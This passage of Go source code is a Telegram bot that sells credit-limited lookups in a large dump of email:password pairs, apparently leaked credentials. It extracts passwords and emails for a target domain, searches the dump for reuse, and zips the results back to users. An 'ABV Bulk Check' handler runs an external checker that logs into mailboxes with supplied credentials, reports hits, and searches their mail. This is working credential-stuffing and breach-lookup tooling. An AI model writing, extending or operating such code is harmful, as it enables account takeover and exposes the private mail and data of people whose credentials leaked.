		elapsed.Round(time.Second),
		formatBytes(indexSize))

	sendMarkdown(bot, chatID, msg)
}

func singlePasswordSearch(bot *tgbotapi.BotAPI, chatID int64, domain string, userID int64) {
	// Check credits first
	if !isOwner(userID) && !useCredit(userID) {
		credits := getUserCredits(userID)
		sendMarkdown(bot, chatID, fmt.Sprintf("❌ *No credits remaining!*\n\n💳 Your balance: %d\n\n👥 Use /ref to get your referral link and earn free searches!", credits))
		return
	}
	
	// Log search
	var username string
	usersDB.QueryRow("SELECT username FROM users WHERE user_id = ?", userID).Scan(&username)
	logSearch(userID, username, domain+" (single)")

	// Send initial message that we'll update
	initMsg := tgbotapi.NewMessage(chatID, fmt.Sprintf("🔑 Single search for: %s\n⏳ Step 1: Finding combos...", domain))
	sentMsg, _ := bot.Send(initMsg)
	msgID := sentMsg.MessageID

	start := time.Now()
	timestamp := time.Now().Unix()

	// Create temp directory for password files
	tempDir := filepath.Join(ResultsDir, fmt.Sprintf("single_%d", timestamp))
	os.MkdirAll(tempDir, 0755)

	// First, find all combos for the domain
	tempFile := filepath.Join(tempDir, "temp.txt")
	cmd := exec.Command("rg", "-ai", "--no-filename", "-N", domain, DataFile)
	outFile, err := os.Create(tempFile)
	if err != nil {
		editMessage(bot, chatID, msgID, "❌ Error creating temp file")
		os.RemoveAll(tempDir)
		return
	}
	cmd.Stdout = outFile
	cmd.Run()
	outFile.Close()

	fileInfo, err := os.Stat(tempFile)
	if err != nil || fileInfo.Size() == 0 {
		os.RemoveAll(tempDir)
		editMessage(bot, chatID, msgID, fmt.Sprintf("❌ No results found for: %s", domain))
		return
	}

	// Extract unique passwords
	passwords := extractPasswords(tempFile)
	os.Remove(tempFile)

	if len(passwords) == 0 {
		os.RemoveAll(tempDir)
		editMessage(bot, chatID, msgID, "❌ No passwords found")
		return
	}

	totalPasswords := len(passwords)

	editMessage(bot, chatID, msgID, fmt.Sprintf("🔑 Single search for: %s\n✅ Found %d unique passwords\n⏳ Step 2: Searching each password...", domain, totalPasswords))

	totalMatches := 0
	filesCreated := 0
	lastUpdate := time.Now()
	lastZipPct := 0
	zipPart := 0

	for i, pass := range passwords {
		if pass == "" || len(pass) < 4 {
			continue
		}

		// Search for this password in the big file
		cmd := exec.Command("rg", "-ai", "--no-filename", "-N", "-F", pass, DataFile)
		output, _ := cmd.Output()

		if len(output) > 0 {
			lines := strings.Split(strings.TrimSpace(string(output)), "\n")
			matches := len(lines)

			if matches > 1 { // Only if found in multiple places
				// Create separate file for this password
				safePass := sanitizeFilename(pass)
				passFile := filepath.Join(tempDir, fmt.Sprintf("%s_%d.txt", safePass, matches))
				os.WriteFile(passFile, output, 0644)
				filesCreated++
				totalMatches += matches
			}
		}

		currentPct := int(float64(i+1) / float64(totalPasswords) * 100)

		// Send partial ZIP every 10% - send immediately then clear folder
		if currentPct >= lastZipPct+10 && filesCreated > 0 {
			zipPart++
			partialZip := filepath.Join(ResultsDir, fmt.Sprintf("%s_part%d_%dpct.zip", domain, zipPart, currentPct))
			
			// Get list of files in tempDir
			files, _ := filepath.Glob(filepath.Join(tempDir, "*.txt"))
			if len(files) > 0 {
				// Create zip with files
				args := append([]string{"-j", partialZip}, files...)
				zipCmd := exec.Command("zip", args...)
				zipCmd.Run()

				if info, err := os.Stat(partialZip); err == nil && info.Size() > 0 {
					log.Printf("Sending partial ZIP: %s, size: %d, files: %d", partialZip, info.Size(), len(files))
					doc := tgbotapi.NewDocument(chatID, tgbotapi.FilePath(partialZip))
					doc.Caption = fmt.Sprintf("📦 *Part %d* (%d%%)\n\n🌐 %s\n📁 Files: %d\n🔢 Matches: %d", zipPart, currentPct, domain, len(files), totalMatches)
					doc.ParseMode = "Markdown"
					_, sendErr := bot.Send(doc)
					if sendErr != nil {
						log.Printf("Error sending partial ZIP: %v", sendErr)
					}
					os.Remove(partialZip)
					
					// Clear temp folder after sending (files already in ZIP)
					for _, f := range files {
						os.Remove(f)
					}
				}
			}
			lastZipPct = currentPct
		}

		// Update progress every 3 seconds (edit same message)
		if time.Since(lastUpdate) > 3*time.Second {
			pct := float64(i+1) / float64(totalPasswords) * 100
			progressBar := makeProgressBar(pct)
			editMessage(bot, chatID, msgID, fmt.Sprintf("🔑 Single search for: %s\n\n%s %.1f%%\n\n⏳ Processing: %d/%d passwords\n📁 Files created: %d\n📦 ZIPs sent: %d", domain, progressBar, pct, i+1, totalPasswords, filesCreated, zipPart))
			lastUpdate = time.Now()
		}
	}

	elapsed := time.Since(start)

	// Check if any remaining files to send
	remainingFiles, _ := filepath.Glob(filepath.Join(tempDir, "*.txt"))
	
	if filesCreated == 0 && len(remainingFiles) == 0 {
		os.RemoveAll(tempDir)
		editMessage(bot, chatID, msgID, fmt.Sprintf("❌ No password reuse found for: %s", domain))
		return
	}

	// Send final ZIP with remaining files
	if len(remainingFiles) > 0 {
		editMessage(bot, chatID, msgID, fmt.Sprintf("🔑 Single search for: %s\n\n✅ Processing complete!\n📦 Sending final part...", domain))

		zipPart++
		finalZip := filepath.Join(ResultsDir, fmt.Sprintf("%s_part%d_FINAL.zip", domain, zipPart))
		args := append([]string{"-j", finalZip}, remainingFiles...)
		zipCmd := exec.Command("zip", args...)
		zipCmd.Run()

		if info, err := os.Stat(finalZip); err == nil && info.Size() > 0 {
			doc := tgbotapi.NewDocument(chatID, tgbotapi.FilePath(finalZip))
			doc.Caption = fmt.Sprintf("✅ *Part %d - FINAL*\n\n🌐 %s\n📁 Files: %d\n🔢 Matches: %d", zipPart, domain, len(remainingFiles), totalMatches)
			doc.ParseMode = "Markdown"
			bot.Send(doc)
			os.Remove(finalZip)
		}
	}

	// Clean up
	os.RemoveAll(tempDir)

	// Delete progress message and send summary
	deleteMsg := tgbotapi.NewDeleteMessage(chatID, msgID)
	bot.Send(deleteMsg)

	summary := fmt.Sprintf("✅ *Single Search Complete!*\n\n🌐 Domain: %s\n🔐 Passwords: %d\n📁 Total files: %d\n🔢 Total matches: %d\n📦 ZIPs sent: %d\n⏱ Time: %v", domain, totalPasswords, filesCreated, totalMatches, zipPart, elapsed.Round(time.Second))
	sendMarkdown(bot, chatID, summary)
}

func singleEmailSearch(bot *tgbotapi.BotAPI, chatID int64, domain string, userID int64) {
	// Check credits first
	if !isOwner(userID) && !useCredit(userID) {
		credits := getUserCredits(userID)
		sendMarkdown(bot, chatID, fmt.Sprintf("❌ *No credits remaining!*\n\n💳 Your balance: %d\n\n👥 Use /ref to get your referral link and earn free searches!", credits))
		return
	}
	
	// Log search
	var username string
	usersDB.QueryRow("SELECT username FROM users WHERE user_id = ?", userID).Scan(&username)
	logSearch(userID, username, domain+" (single-email)")

	// Send initial message
	initMsg := tgbotapi.NewMessage(chatID, fmt.Sprintf("📧 Single email search for: %s\n⏳ Step 1: Finding combos...", domain))
	sentMsg, _ := bot.Send(initMsg)
	msgID := sentMsg.MessageID

	start := time.Now()
	timestamp := time.Now().Unix()

	// Create temp directory
	tempDir := filepath.Join(ResultsDir, fmt.Sprintf("single_email_%d", timestamp))
	os.MkdirAll(tempDir, 0755)

	// Find all combos for the domain
	tempFile := filepath.Join(tempDir, "temp.txt")
	cmd := exec.Command("rg", "-ai", "--no-filename", "-N", domain, DataFile)
	outFile, err := os.Create(tempFile)
	if err != nil {
		editMessage(bot, chatID, msgID, "❌ Error creating temp file")
		os.RemoveAll(tempDir)
		return
	}
	cmd.Stdout = outFile
	cmd.Run()
	outFile.Close()

	fileInfo, err := os.Stat(tempFile)
	if err != nil || fileInfo.Size() == 0 {
		os.RemoveAll(tempDir)
		editMessage(bot, chatID, msgID, fmt.Sprintf("❌ No results found for: %s", domain))
		return
	}

	// Extract unique emails
	emails := extractEmails(tempFile)
	os.Remove(tempFile)

	if len(emails) == 0 {
		os.RemoveAll(tempDir)
		editMessage(bot, chatID, msgID, "❌ No emails found")
		return
	}

	totalEmails := len(emails)

	editMessage(bot, chatID, msgID, fmt.Sprintf("📧 Single email search for: %s\n✅ Found %d unique emails\n⏳ Step 2: Searching each email...", domain, totalEmails))

	totalMatches := 0
	filesCreated := 0
	lastUpdate := time.Now()
	lastZipPct := 0
	zipPart := 0

	for i, email := range emails {
		if email == "" || len(email) < 5 {
			continue
		}

		// Search for this email in the big file
		cmd := exec.Command("rg", "-ai", "--no-filename", "-N", "-F", email, DataFile)
		output, _ := cmd.Output()

		if len(output) > 0 {
			lines := strings.Split(strings.TrimSpace(string(output)), "\n")
			matches := len(lines)

			if matches > 1 { // Only if found in multiple places
				safeEmail := sanitizeFilename(email)
				emailFile := filepath.Join(tempDir, fmt.Sprintf("%s_%d.txt", safeEmail, matches))
				os.WriteFile(emailFile, output, 0644)
				filesCreated++
				totalMatches += matches
			}
		}

		currentPct := int(float64(i+1) / float64(totalEmails) * 100)

		// Send partial ZIP every 10%
		if currentPct >= lastZipPct+10 && filesCreated > 0 {
			zipPart++
			partialZip := filepath.Join(ResultsDir, fmt.Sprintf("%s_email_part%d_%dpct.zip", domain, zipPart, currentPct))
			
			files, _ := filepath.Glob(filepath.Join(tempDir, "*.txt"))
			if len(files) > 0 {
				args := append([]string{"-j", partialZip}, files...)
				zipCmd := exec.Command("zip", args...)
				zipCmd.Run()

				if info, err := os.Stat(partialZip); err == nil && info.Size() > 0 {
					doc := tgbotapi.NewDocument(chatID, tgbotapi.FilePath(partialZip))
					doc.Caption = fmt.Sprintf("📦 *Part %d* (%d%%)\n\n🌐 %s\n📁 Files: %d\n🔢 Matches: %d", zipPart, currentPct, domain, len(files), totalMatches)
					doc.ParseMode = "Markdown"
					bot.Send(doc)
					os.Remove(partialZip)
					
					for _, f := range files {
						os.Remove(f)
					}
				}
			}
			lastZipPct = currentPct
		}

		// Update progress every 3 seconds
		if time.Since(lastUpdate) > 3*time.Second {
			pct := float64(i+1) / float64(totalEmails) * 100
			progressBar := makeProgressBar(pct)
			editMessage(bot, chatID, msgID, fmt.Sprintf("📧 Single email search for: %s\n\n%s %.1f%%\n\n⏳ Processing: %d/%d emails\n📁 Files created: %d\n📦 ZIPs sent: %d", domain, progressBar, pct, i+1, totalEmails, filesCreated, zipPart))
			lastUpdate = time.Now()
		}
	}

	elapsed := time.Since(start)

	// Check if any remaining files to send
	remainingFiles, _ := filepath.Glob(filepath.Join(tempDir, "*.txt"))
	
	if filesCreated == 0 && len(remainingFiles) == 0 {
		os.RemoveAll(tempDir)
		editMessage(bot, chatID, msgID, fmt.Sprintf("❌ No email reuse found for: %s", domain))
		return
	}

	// Send final ZIP with remaining files
	if len(remainingFiles) > 0 {
		editMessage(bot, chatID, msgID, fmt.Sprintf("📧 Single email search for: %s\n\n✅ Processing complete!\n📦 Sending final part...", domain))

		zipPart++
		finalZip := filepath.Join(ResultsDir, fmt.Sprintf("%s_email_part%d_FINAL.zip", domain, zipPart))
		args := append([]string{"-j", finalZip}, remainingFiles...)
		zipCmd := exec.Command("zip", args...)
		zipCmd.Run()

		if info, err := os.Stat(finalZip); err == nil && info.Size() > 0 {
			doc := tgbotapi.NewDocument(chatID, tgbotapi.FilePath(finalZip))
			doc.Caption = fmt.Sprintf("✅ *Part %d - FINAL*\n\n🌐 %s\n📁 Files: %d\n🔢 Matches: %d", zipPart, domain, len(remainingFiles), totalMatches)
			doc.ParseMode = "Markdown"
			bot.Send(doc)
			os.Remove(finalZip)
		}
	}

	// Clean up
	os.RemoveAll(tempDir)

	// Delete progress message and send summary
	deleteMsg := tgbotapi.NewDeleteMessage(chatID, msgID)
	bot.Send(deleteMsg)

	summary := fmt.Sprintf("✅ *Single Email Search Complete!*\n\n🌐 Domain: %s\n📧 Emails: %d\n📁 Total files: %d\n🔢 Total matches: %d\n📦 ZIPs sent: %d\n⏱ Time: %v", domain, totalEmails, filesCreated, totalMatches, zipPart, elapsed.Round(time.Second))
	sendMarkdown(bot, chatID, summary)
}

func extractEmails(inputFile string) []string {
	file, err := os.Open(inputFile)
	if err != nil {
		return nil
	}
	defer file.Close()

	emailSet := make(map[string]bool)
	scanner := bufio.NewScanner(file)
	buf := make([]byte, 0, 1024*1024)
	scanner.Buffer(buf, 1024*1024)

	for scanner.Scan() {
		line := scanner.Text()
		parts := strings.Split(line, ":")
		if len(parts) >= 2 {
			email := parts[0]
			if strings.Contains(email, "@") && len(email) >= 5 && len(email) <= 100 {
				emailSet[strings.ToLower(email)] = true
			}
		}
	}

	var emails []string
	for e := range emailSet {
		emails = append(emails, e)
	}
	return emails
}

func sendProjectBackup(bot *tgbotapi.BotAPI, chatID int64) {
	sendText(bot, chatID, "📦 Creating project backup...")

	// Create zip file
	// Not available on Codeanywhere
	sendText(bot, chatID, "❌ This command is not available on Codeanywhere deployment")
	return
	zipFile := "backup.zip"
	os.Remove(zipFile) // Remove old backup

	cmd := exec.Command("zip", "-r", zipFile, ".",
		"-x", "data.txt",
		"-x", "index.db",
		"-x", "uploads/*",
		"-x", "results/*",
		"-x", "venv/*",
		"-x", ".git/*",
		"-x", "*.log")
	cmd.Run()

	// Check if created
	if _, err := os.Stat(zipFile); os.IsNotExist(err) {
		sendText(bot, chatID, "❌ Error creating backup")
		return
	}

	// Get file size
	info, _ := os.Stat(zipFile)
	fileSize := info.Size()

	// If file is > 45MB, upload to file.io instead
	if fileSize > 45*1024*1024 {
		sendText(bot, chatID, "📤 File too large for Telegram, uploading to file.io...")
		downloadURL := uploadToFileIO(zipFile)
		if downloadURL != "" {
			sendMarkdown(bot, chatID, fmt.Sprintf("✅ *Project Backup*\n\n📁 Size: %s\n🔗 Download: %s\n\n⚠️ Link expires after download!", formatBytes(fileSize), downloadURL))
		} else {
			sendText(bot, chatID, "❌ Error uploading to file.io")
		}
		os.Remove(zipFile)
		return
	}

	// Send file via Telegram
	doc := tgbotapi.NewDocument(chatID, tgbotapi.FilePath(zipFile))
	doc.Caption = fmt.Sprintf("✅ Project Backup\n\n📁 Size: %s\n\nContains: source code, binaries, config", formatBytes(fileSize))
	_, err := bot.Send(doc)
	if err != nil {
		sendText(bot, chatID, fmt.Sprintf("❌ Error sending file: %v", err))
	}
	os.Remove(zipFile)
}

func uploadToFileIO(filePath string) string {
	// Use curl to upload to file.io
	cmd := exec.Command("curl", "-s", "-F", fmt.Sprintf("file=@%s", filePath), "https://file.io")
	output, err := cmd.Output()
	if err != nil {
		log.Printf("file.io upload error: %v", err)
		return ""
	}
	
	// Parse JSON response
	type FileIOResponse struct {
		Success bool   `json:"success"`
		Link    string `json:"link"`
	}
	
	var resp FileIOResponse
	if err := json.Unmarshal(output, &resp); err != nil {
		log.Printf("file.io parse error: %v", err)
		return ""
	}
	
	if resp.Success {
		return resp.Link
	}
	return ""
}

var gofileToken string

func getGofileToken() string {
	if gofileToken != "" {
		return gofileToken
	}
	
	// Create guest account
	resp, err := http.Post("https://api.gofile.io/accounts", "application/json", nil)
	if err != nil {
		log.Printf("Gofile account error: %v", err)
		return ""
	}
	defer resp.Body.Close()
	
	type AccountResp struct {
		Status string `json:"status"`
		Data   struct {
			Token string `json:"token"`
		} `json:"data"`
	}
	
	var accResp AccountResp
	if err := json.NewDecoder(resp.Body).Decode(&accResp); err != nil {
		log.Printf("Gofile account decode error: %v", err)
		return ""
	}
	
	gofileToken = accResp.Data.Token
	log.Printf("Gofile token: %s", gofileToken)
	return gofileToken
}

func downloadGofile(url string, destFile string, progressCallback func(written int64, total int64)) (int64, error) {
	token := getGofileToken()
	if token == "" {
		return 0, fmt.Errorf("failed to get gofile token")
	}
	
	client := &http.Client{}
	req, err := http.NewRequest("GET", url, nil)
	if err != nil {
		return 0, err
	}
	
	// Set required headers and cookie
	req.Header.Set("Cookie", "accountToken="+token)
	req.Header.Set("Accept", "*/*")
	req.Header.Set("Referer", "https://gofile.io/")
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36")
	
	resp, err := client.Do(req)
	if err != nil {
		return 0, err
	}
	defer resp.Body.Close()
	
	if resp.StatusCode != 200 {
		return 0, fmt.Errorf("HTTP %d", resp.StatusCode)
	}
	
	// Check content type - if HTML, it's an error page
	contentType := resp.Header.Get("Content-Type")
	if strings.Contains(contentType, "text/html") {
		return 0, fmt.Errorf("got HTML instead of file - link may be expired or require auth")
	}
	
	out, err := os.Create(destFile)
	if err != nil {
		return 0, err
	}
	defer out.Close()
	
	contentLength := resp.ContentLength
	var written int64
	buf := make([]byte, 1024*1024)
	lastCallback := time.Now()
	
	for {
		n, readErr := resp.Body.Read(buf)
		if n > 0 {
			out.Write(buf[:n])
			written += int64(n)
			
			if progressCallback != nil && time.Since(lastCallback) > 2*time.Second {
				progressCallback(written, contentLength)
				lastCallback = time.Now()
			}
		}
		if readErr != nil {
			break
		}
	}
	
	return written, nil
}

func isGofileURL(url string) bool {
	return strings.Contains(url, "gofile.io")
}

func sanitizeFilename(s string) string {
	// Replace unsafe characters for filenames
	replacer := strings.NewReplacer(
		"/", "_",
		"\\", "_",
		":", "_",
		"*", "_",
		"?", "_",
		"\"", "_",
		"<", "_",
		">", "_",
		"|", "_",
		" ", "_",
	)
	result := replacer.Replace(s)
	if len(result) > 50 {
		result = result[:50]
	}
	return result
}

func extractPasswords(inputFile string) []string {
	file, err := os.Open(inputFile)
	if err != nil {
		return nil
	}
	defer file.Close()

	passwordSet := make(map[string]bool)
	scanner := bufio.NewScanner(file)
	buf := make([]byte, 0, 1024*1024)
	scanner.Buffer(buf, 1024*1024)

	for scanner.Scan() {
		line := scanner.Text()
		parts := strings.Split(line, ":")
		if len(parts) >= 2 {
			pass := parts[len(parts)-1]
			if len(pass) >= 4 && len(pass) <= 50 {
				passwordSet[pass] = true
			}
		}
	}

	var passwords []string
	for p := range passwordSet {
		passwords = append(passwords, p)
	}
	return passwords
}

// ABV Bulk file storage: chatID -> filepath
var abvBulkFiles sync.Map
// ABV Reply file storage: chatID -> *tgbotapi.Message
var abvReplyFiles sync.Map

func handleABVBulkFile(bot *tgbotapi.BotAPI, msg *tgbotapi.Message) {
	chatID := msg.Chat.ID
	doc := msg.Document

	// Download file
	fileConfig := tgbotapi.FileConfig{FileID: doc.FileID}
	file, err := bot.GetFile(fileConfig)
	if err != nil {
		sendText(bot, chatID, fmt.Sprintf("❌ Error getting file: %v", err))
		return
	}

	fileURL := file.Link(botToken)
	resp, err := http.Get(fileURL)
	if err != nil {
		sendText(bot, chatID, fmt.Sprintf("❌ Download error: %v", err))
		return
	}
	defer resp.Body.Close()

	// Save to temp file
	tmpFile := filepath.Join(UploadsDir, fmt.Sprintf("abv_bulk_%d_%d.txt", chatID, time.Now().Unix()))
	out, err := os.Create(tmpFile)
	if err != nil {
		sendText(bot, chatID, fmt.Sprintf("❌ File error: %v", err))
		return
	}
	io.Copy(out, resp.Body)
	out.Close()

	// Count lines
	lineCount := countLines(tmpFile)

	// Store file path
	abvBulkFiles.Store(chatID, tmpFile)

	msgObj := tgbotapi.NewMessage(chatID, fmt.Sprintf("✅ File received: %d credentials\n\n🔍 Now enter search query (or send `-` for no search):", lineCount))
	msgObj.ParseMode = "Markdown"
	msgObj.ReplyMarkup = tgbotapi.ForceReply{ForceReply: true, Selective: true}
	sendTextAndDelete(bot, msgObj)
	userStates.Store(chatID, "waiting_abv_query")
}

func handleABVBulkQuery(bot *tgbotapi.BotAPI, chatID int64, query string) {
	// Get stored file
	filePathI, ok := abvBulkFiles.Load(chatID)
	if !ok {
		sendText(bot, chatID, "❌ No file found. Send file first with /abvbulk")
		return
	}
	filePath := filePathI.(string)
	abvBulkFiles.Delete(chatID)

	if query == "-" {
		query = ""
	}

	// Read credentials
	file, err := os.Open(filePath)
	if err != nil {
		sendText(bot, chatID, fmt.Sprintf("❌ Error reading file: %v", err))
		return
	}
	defer file.Close()

	var creds [][]string
	scanner := bufio.NewScanner(file)
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line == "" {
			continue
		}
		parts := strings.SplitN(line, ":", 2)
		if len(parts) == 2 {
			creds = append(creds, []string{parts[0], parts[1]})
		}
	}
	os.Remove(filePath)

	if len(creds) == 0 {
		sendText(bot, chatID, "❌ No valid credentials found")
		return
	}

	// Send initial progress
	initMsg := tgbotapi.NewMessage(chatID, fmt.Sprintf("📧 *ABV Bulk Check*\n\n📊 Total: %d\n🔍 Query: %s\n\n⏳ Starting...", len(creds), query))
	initMsg.ParseMode = "Markdown"
	sentMsg, _ := bot.Send(initMsg)
	msgID := sentMsg.MessageID

	// Results
	var hits []string
	var fails []string
	var customs []string

	lastUpdate := time.Now()

	for i, cred := range creds {
		email := cred[0]
		password := cred[1]

		// Run checker
		cmd := exec.Command("python3", "abv_checker.py", email, password, query)
		output, _ := cmd.CombinedOutput()

		var result map[string]interface{}
		if err := json.Unmarshal(output, &result); err != nil {
			fails = append(fails, fmt.Sprintf("%s:%s | Error: %v", email, password, err))
			continue
		}

		status, _ := result["status"].(string)

		switch status {
		case "SUCCESS":
			totalMails := "0"
			if tm, ok := result["total_mails"]; ok && tm != nil {
				totalMails = fmt.Sprintf("%v", tm)
			}
			messages := []string{}
			if msgs, ok := result["messages"].([]interface{}); ok {
				for _, m := range msgs {
					messages = append(messages, fmt.Sprintf("%v", m))
				}
			}
			hitLine := fmt.Sprintf("%s:%s | Mails: %s", email, password, totalMails)
			if len(messages) > 0 {
				hitLine += fmt.Sprintf(" | Found: %s", strings.Join(messages, ", "))
			}
			hits = append(hits, hitLine)
		case "CUSTOM":
			totalMails := "0"
			if tm, ok := result["total_mails"]; ok && tm != nil {
				totalMails = fmt.Sprintf("%v", tm)
			}
			customs = append(customs, fmt.Sprintf("%s:%s | Mails: %s | No match for query", email, password, totalMails))
		default:
			fails = append(fails, fmt.Sprintf("%s:%s", email, password))
		}

		// Update progress every 3 seconds
		if time.Since(lastUpdate) > 3*time.Second {
			pct := float64(i+1) / float64(len(creds)) * 100
			progressBar := makeProgressBar(pct)
			editMsgMarkdown(bot, chatID, msgID, fmt.Sprintf("📧 *ABV Bulk Check*\n\n%s %.1f%%\n\n✅ Hits: %d\n⚠️ Custom: %d\n❌ Fails: %d\n\n⏳ %d/%d",
				progressBar, pct, len(hits), len(customs), len(fails), i+1, len(creds)))
			lastUpdate = time.Now()
		}
	}

	// Create result files
	timestamp := time.Now().Unix()

	if len(hits) > 0 {
		hitsFile := filepath.Join(ResultsDir, fmt.Sprintf("abv_hits_%d.txt", timestamp))
		os.WriteFile(hitsFile, []byte(strings.Join(hits, "\n")), 0644)
		doc := tgbotapi.NewDocument(chatID, tgbotapi.FilePath(hitsFile))
		doc.Caption = fmt.Sprintf("✅ *ABV Hits: %d*", len(hits))
		doc.ParseMode = "Markdown"
		bot.Send(doc)
		os.Remove(hitsFile)
	}

	if len(customs) > 0 {
		customFile := filepath.Join(ResultsDir, fmt.Sprintf("abv_custom_%d.txt", timestamp))
		os.WriteFile(customFile, []byte(strings.Join(customs, "\n")), 0644)
		doc := tgbotapi.NewDocument(chatID, tgbotapi.FilePath(customFile))
		doc.Caption = fmt.Sprintf("⚠️ *ABV Custom (no query match): %d*", len(customs))
		doc.ParseMode = "Markdown"
		bot.Send(doc)
		os.Remove(customFile)
	}

	if len(fails) > 0 {
		failsFile := filepath.Join(ResultsDir, fmt.Sprintf("abv_fails_%d.txt", timestamp))
		os.WriteFile(failsFile, []byte(strings.Join(fails, "\n")), 0644)
		doc := tgbotapi.NewDocument(chatID, tgbotapi.FilePath(failsFile))
		doc.Caption = fmt.Sprintf("❌ *ABV Fails: %d*", len(fails))
		doc.ParseMode = "Markdown"
		bot.Send(doc)
		os.Remove(failsFile)
	}

	// Delete progress message
	deleteMsg := tgbotapi.NewDeleteMessage(chatID, msgID)
	bot.Send(deleteMsg)

	// Send summary
	summary := fmt.Sprintf("✅ *ABV Bulk Complete!*\n\n📊 Total: %d\n✅ Hits: %d\n⚠️ Custom: %d\n❌ Fails: %d",
		len(creds), len(hits), len(customs), len(fails))
	sendMarkdown(bot, chatID, summary)
}

func handleGenericFile(bot *tgbotapi.BotAPI, msg *tgbotapi.Message) {
	chatID := msg.Chat.ID
	userID := msg.From.ID
	doc := msg.Document
	
	// Check if owner and txt file - auto upload to data.txt
	if isOwner(userID) && (strings.HasSuffix(strings.ToLower(doc.FileName), ".txt") || strings.HasSuffix(strings.ToLower(doc.FileName), ".csv")) {
		go handleDirectFileUpload(bot, msg)
		return
	}
	
	// Just acknowledge file received with instructions
	replyMsg := tgbotapi.NewMessage(chatID, fmt.Sprintf("📁 *File received:* `%s`\n📏 Size: %s\n\n📝 Reply to this file with:\n• `/split` - Split into 500-line files\n• `/abvbulk` - Start ABV bulk check\n\n⚠️ *Telegram limit:* 20MB max for bot downloads", doc.FileName, formatBytes(int64(doc.FileSize))))
	replyMsg.ParseMode = "Markdown"
	replyMsg.ReplyToMessageID = msg.MessageID
	sendTextAndDelete(bot, replyMsg)
}

func handleDirectFileUpload(bot *tgbotapi.BotAPI, msg *tgbotapi.Message) {
	chatID := msg.Chat.ID
	doc := msg.Document
	
	// Check file size (Telegram Bot API limit is 20MB)
	if doc.FileSize > 20*1024*1024 {
		sendMarkdown(bot, chatID, fmt.Sprintf("❌ *File too large!*\n\n📁 File: `%s`\n📏 Size: %s\n\n⚠️ Telegram Bot API limit: *20MB*\n\n💡 Use `/upload <url>` with a direct download link instead.", doc.FileName, formatBytes(int64(doc.FileSize))))
		return
	}
	
	sendText(bot, chatID, fmt.Sprintf("📤 Uploading: %s (%s)\n⏳ Downloading from Telegram...", doc.FileName, formatBytes(int64(doc.FileSize))))
	
	// Download file from Telegram
	fileConfig := tgbotapi.FileConfig{FileID: doc.FileID}
	file, err := bot.GetFile(fileConfig)
	if err != nil {
		sendText(bot, chatID, fmt.Sprintf("❌ Error getting file: %v", err))
		return
	}
	
	fileURL := file.Link(botToken)
	resp, err := http.Get(fileURL)
	if err != nil {
		sendText(bot, chatID, fmt.Sprintf("❌ Download error: %v", err))
		return
	}
	defer resp.Body.Close()
	
	// Save to temp file
	tmpFile := filepath.Join(UploadsDir, fmt.Sprintf("tg_%d_%s", time.Now().Unix(), doc.FileName))
	out, err := os.Create(tmpFile)
	if err != nil {
		sendText(bot, chatID, fmt.Sprintf("❌ Error creating temp file: %v", err))
		return
	}
	
	written, err := io.Copy(out, resp.Body)
	out.Close()
	if err != nil {
		os.Remove(tmpFile)
		sendText(bot, chatID, fmt.Sprintf("❌ Error saving file: %v", err))
		return
	}
	
	// Count lines
	lineCount := countLines(tmpFile)
	
	sendText(bot, chatID, fmt.Sprintf("📥 Downloaded: %s\n📊 Lines: %d\n⏳ Merging to database...", formatBytes(written), lineCount))
	
	// Append to data.txt
	mergeErr := appendToDataFile(tmpFile)
	os.Remove(tmpFile)
	
	if mergeErr != nil {
		sendText(bot, chatID, fmt.Sprintf("❌ Merge error: %v", mergeErr))
		return
	}
	
	// Update stats
	uploadStats.mu.Lock()
	uploadStats.TotalFiles++
	uploadStats.TotalLines += int64(lineCount)
	uploadStats.TotalSize += written
	uploadStats.LastUpload = time.Now()
	uploadStats.mu.Unlock()
	saveUploadStats()
	
	// Track uploaded file
	addUploadedFile(doc.FileName, "telegram", written, int64(lineCount))
	
	// Get current data.txt stats
	dataInfo, _ := os.Stat(DataFile)
	var dataSize int64
	if dataInfo != nil {
		dataSize = dataInfo.Size()
	}
	
	sendMarkdown(bot, chatID, fmt.Sprintf("✅ *Upload Complete!*\n\n📁 File: `%s`\n📏 Size: %s\n📊 Lines: %d\n\n💾 Database size: %s", doc.FileName, formatBytes(written), lineCount, formatBytes(dataSize)))
}

func handleSplitFile(bot *tgbotapi.BotAPI, fileMsg *tgbotapi.Message, chatID int64) {
	doc := fileMsg.Document
	
	sendText(bot, chatID, fmt.Sprintf("✂️ Splitting file: %s\n⏳ Downloading...", doc.FileName))
	
	// Download file
	fileConfig := tgbotapi.FileConfig{FileID: doc.FileID}
	file, err := bot.GetFile(fileConfig)
	if err != nil {
		sendText(bot, chatID, fmt.Sprintf("❌ Error: %v", err))
		return
	}
	
	fileURL := file.Link(botToken)
	resp, err := http.Get(fileURL)
	if err != nil {
		sendText(bot, chatID, fmt.Sprintf("❌ Download error: %v", err))
		return
	}
	defer resp.Body.Close()
	
	// Read all lines
	scanner := bufio.NewScanner(resp.Body)
	buf := make([]byte, 0, 1024*1024)
	scanner.Buffer(buf, 10*1024*1024)
	
	var allLines []string
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line != "" {
			allLines = append(allLines, line)
		}
	}
	
	if len(allLines) == 0 {
		sendText(bot, chatID, "❌ File is empty")
		return
	}
	
	// Split into chunks of 500
	chunkSize := 500
	totalChunks := (len(allLines) + chunkSize - 1) / chunkSize
	
	sendText(bot, chatID, fmt.Sprintf("✂️ Splitting %d lines into %d files...", len(allLines), totalChunks))
	
	baseName := strings.TrimSuffix(doc.FileName, filepath.Ext(doc.FileName))
	timestamp := time.Now().Unix()
	
	for i := 0; i < totalChunks; i++ {
		start := i * chunkSize
		end := start + chunkSize
		if end > len(allLines) {
			end = len(allLines)
		}
		
		chunk := allLines[start:end]
		
		// Create chunk file
		chunkFile := filepath.Join(ResultsDir, fmt.Sprintf("%s_part%d_%d.txt", baseName, i+1, timestamp))
		os.WriteFile(chunkFile, []byte(strings.Join(chunk, "\n")), 0644)
		
		// Send file
		docMsg := tgbotapi.NewDocument(chatID, tgbotapi.FilePath(chunkFile))
		docMsg.Caption = fmt.Sprintf("📄 Part %d/%d (%d lines)", i+1, totalChunks, len(chunk))
		bot.Send(docMsg)
		
		os.Remove(chunkFile)
	}
	
	sendMarkdown(bot, chatID, fmt.Sprintf("✅ *Split complete!*\n\n📊 Total: %d lines\n📁 Files: %d\n📏 Lines per file: %d", len(allLines), totalChunks, chunkSize))
}

func handleABVReplyQuery(bot *tgbotapi.BotAPI, chatID int64, query string) {
	// Get stored file message
